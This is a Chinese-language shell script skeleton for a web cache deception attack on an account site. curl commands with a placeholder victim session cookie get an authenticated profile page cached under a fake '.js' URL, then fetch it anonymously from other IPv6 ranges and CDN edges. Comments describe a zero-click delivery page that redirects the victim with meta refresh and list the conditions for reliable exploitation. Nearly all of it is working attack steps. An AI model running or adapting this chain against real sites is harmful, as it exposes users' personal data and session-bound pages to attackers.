# 端到端验证骨架（Linux，curl 控制 IPv6 源 /64；--noproxy 直连）

UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131 Safari/537.36"
CK='Cookie: OGMAUTHV1=<victim-session>; sa[dc]=<device-trust>'
TAG=$(openssl rand -hex 6)
URL="https://account.example.com/profile.${TAG}.js"

# 1) 已认证触发（源 /64 #1），应看到 404 + 21228B + desc=MISS + PII
curl -sS -6 --interface 2a01:xxxx:1::a001 --noproxy '*' -A "$UA" -H "$CK" \
  -o trig.body -D trig.hdr -w '%{http_code} %{size_download} %{remote_ip}\n' "$URL"
grep -o 'desc=[A-Z]*' trig.hdr | head -1
grep -c '<PII 标记>' trig.body

# 2) 0.1s 后匿名取回（源 /64 #2，无 Cookie），应 desc=HIT + 同 sha + 同 PII
curl -sS -6 --interface 2a01:xxxx:2::a001 --noproxy '*' -A "$UA" \
  -o retr.body -D retr.hdr -w '%{http_code} %{size_download} %{remote_ip}\n' "$URL"
sha256sum trig.body retr.body

# 3) 多边缘探测（同区父层通常共享）：--resolve 到不同边缘 IP，0.5s 内并发/串行各取一次
for E in <edge-ipv6-1> <edge-ipv6-2>; do
  curl -sS -6 --interface 2a01:xxxx:3::a001 --noproxy '*' -A "$UA" \
    --resolve "account.example.com:443:[$E]" -o e.body -D e.hdr \
    -w "$E %{http_code} %{size_download}\n" "$URL"
  grep -o 'desc=[A-Z]*' e.hdr | head -1; grep -c '<PII 标记>' e.body
done

# 4) 零点击投递验证：真实 Chromium 打开攻击者页面后自动跳转
# <meta http-equiv="refresh" content="0;url=https://account.example.com/profile.<tag>.js">
# 用 Playwright 监听 request 事件，确认导航请求头 Cookie 含会话标识、
# Sec-Fetch-Site: cross-site / Sec-Fetch-Mode: navigate / Sec-Fetch-Dest: document；
# 随后 1s 内按上面步骤 2 匿名取回，命中 HIT 即为完整链。

# 判据/坑：
# - 缓存键不含 Cookie：同一 URL 的匿名取回能拿到登录态页；若恒为游客页则不可利用。
# - TTL 短（本例约 9s），且重复 HIT 不续期；必须触发后立即取回。
# - 投递需顶级导航（链接/meta refresh/location.assign）；iframe/script/img 等子资源请求不会带 Lax Cookie。
# - 攻击者需与受害者落在共享父层的同区边缘；换地域出口常 MISS。
# - 若受害者浏览器被 WAF/bot 规则返回 403，仍可能已把源站 PII 页写入缓存，务必以匿名取回结果为准。